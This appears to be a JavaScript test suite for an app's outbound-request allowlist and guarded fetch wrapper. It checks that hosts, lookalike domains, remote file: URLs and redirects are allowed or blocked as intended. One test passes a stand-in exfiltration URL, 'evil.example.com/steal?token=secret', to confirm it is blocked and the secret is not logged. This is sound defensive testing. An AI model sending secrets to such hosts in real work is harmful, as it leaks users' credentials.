const { expect } = require("chai");
const { outboundVerdict, blockedRequestMessage } = require("../dist/config/outboundRule");
const { createGuardedFetch, OutboundBlockedError } = require("../dist/utils/guardedFetch");

describe("The outbound rule: only What leaves this machine's hosts", () => {
  it("allows every host the page lists, and subdomains only where the entry is wildcard", () => {
    for (const url of [
      "https://fi-fore.com/releases/latest.yml",
      "https://prometheusgr.github.io/fi-fore/latest.yml",
      "https://github.com/prometheusgr/fi-fore/releases/download/v1/fi-fore.exe",
      "https://release-assets.githubusercontent.com/abc",
      "https://beta-bridge.simplefin.org/simplefin/accounts",
    ]) {
      expect(outboundVerdict(url), url).to.deep.equal({ allowed: true });
    }
  });

  it("refuses a subdomain of an exact host", () => {
    for (const url of ["https://api.github.com/x", "https://gist.github.com/x", "https://evil.fi-fore.com/x"]) {
      expect(outboundVerdict(url).allowed, url).to.equal(false);
    }
  });

  it("blocks a host the page doesn't list, naming the host only", () => {
    expect(outboundVerdict("https://redirector.gvt1.com/edgedl/chrome/dict/en-us-10-1.bdic?x=1")).to.deep.equal({
      allowed: false,
      host: "redirector.gvt1.com",
    });
    expect(outboundVerdict("wss://tracker.example.com/socket")).to.deep.equal({ allowed: false, host: "tracker.example.com" });
  });

  it("blocks a lookalike that only starts with a listed host", () => {
    expect(outboundVerdict("https://fi-fore.com.evil.example/latest.yml").allowed).to.equal(false);
    expect(outboundVerdict("https://notsimplefin.org/").allowed).to.equal(false);
  });

  it("allows the app's own server on loopback", () => {
    for (const url of ["http://127.0.0.1:3000/", "http://localhost:51234/api/accounts", "http://[::1]:3000/"]) {
      expect(outboundVerdict(url), url).to.deep.equal({ allowed: true });
    }
  });

  it("allows schemes that never leave the machine", () => {
    for (const url of ["data:text/html,hi", "devtools://devtools/bundled/inspector.html", "file:///C:/app/index.html", "blob:http://127.0.0.1:3000/x"]) {
      expect(outboundVerdict(url), url).to.deep.equal({ allowed: true });
    }
  });

  it("blocks a file: URL naming a remote host, which Windows opens over SMB", () => {
    expect(outboundVerdict("file://evil.example/share/a.png")).to.deep.equal({ allowed: false, host: "evil.example" });
    expect(outboundVerdict("file://localhost/C:/app/index.html")).to.deep.equal({ allowed: true });
  });

  it("blocks a URL it cannot read", () => {
    expect(outboundVerdict("not a url").allowed).to.equal(false);
  });

  it("words the log line with the host and no path or query", () => {
    expect(blockedRequestMessage("redirector.gvt1.com")).to.equal(
      "Blocked a request to redirector.gvt1.com: not on What leaves this machine",
    );
  });
});

describe("guardedFetch: Node requests go through the same rule", () => {
  function fakeFetch(responses = {}) {
    const calls = [];
    const fetchImpl = async (url, init) => {
      calls.push({ url, init });
      return responses[url] ?? new Response("ok", { status: 200 });
    };
    return { calls, fetchImpl };
  }

  it("sends a request to a listed host", async () => {
    const { calls, fetchImpl } = fakeFetch();
    const logged = [];
    const res = await createGuardedFetch(fetchImpl, (m) => logged.push(m))("https://beta-bridge.simplefin.org/simplefin/accounts", {
      headers: { Authorization: "Basic x" },
    });
    expect(res.status).to.equal(200);
    expect(calls.map((c) => c.url)).to.deep.equal(["https://beta-bridge.simplefin.org/simplefin/accounts"]);
    expect(logged).to.deep.equal([]);
  });

  it("refuses an unlisted host without sending anything, and logs the host only", async () => {
    const { calls, fetchImpl } = fakeFetch();
    const logged = [];
    const guarded = createGuardedFetch(fetchImpl, (m) => logged.push(m));
    let error;
    try {
      await guarded("https://evil.example.com/steal?token=secret");
    } catch (err) {
      error = err;
    }
    expect(error).to.be.instanceOf(OutboundBlockedError);
    expect(error.message).to.not.include("secret");
    expect(calls).to.deep.equal([]);
    expect(logged).to.deep.equal(["Blocked a request to evil.example.com: not on What leaves this machine"]);
  });

  it("never follows a redirect on its own, so it cannot land on an unlisted host", async () => {
    const { calls, fetchImpl } = fakeFetch();
    await createGuardedFetch(fetchImpl, () => {})("https://fi-fore.com/latest.yml");
    expect(calls[0].init.redirect).to.equal("error");
  });

  it("checks the next hop when the caller follows a redirect by hand", async () => {
    const redirect = new Response(null, { status: 302, headers: { Location: "https://evil.example.com/next" } });
    const { calls, fetchImpl } = fakeFetch({ "https://fi-fore.com/latest.yml": redirect });
    const guarded = createGuardedFetch(fetchImpl, () => {});
    const res = await guarded("https://fi-fore.com/latest.yml", { redirect: "manual" });
    expect(calls[0].init.redirect).to.equal("manual");
    let error;
    try {
      await guarded(new URL(res.headers.get("location"), "https://fi-fore.com/").toString(), { redirect: "manual" });
    } catch (err) {
      error = err;
    }
    expect(error).to.be.instanceOf(OutboundBlockedError);
    expect(calls).to.have.length(1);
  });
});

describe("The app's SimpleFIN requests use guardedFetch", () => {
  const { ServiceContainer } = require("../dist/core/ServiceContainer");
  const { DatabaseManager } = require("../dist/database/DatabaseManager");
  const { getTestDatabasePath } = require("./helpers/testDatabase");
  const { guardedFetch } = require("../dist/utils/guardedFetch");
  let dbManager;

  before(async () => {
    dbManager = DatabaseManager.getTestInstance(getTestDatabasePath("outbound-rule-container"));
    await dbManager.waitUntilReady();
  });

  after(async () => {
    if (dbManager) await dbManager.close();
  });

  it("wires the sync service to the guarded fetch, not the bare one", () => {
    const service = ServiceContainer.forDatabase(dbManager).get("simpleFinSyncService");
    expect(service.fetchImpl).to.equal(guardedFetch);
  });
});
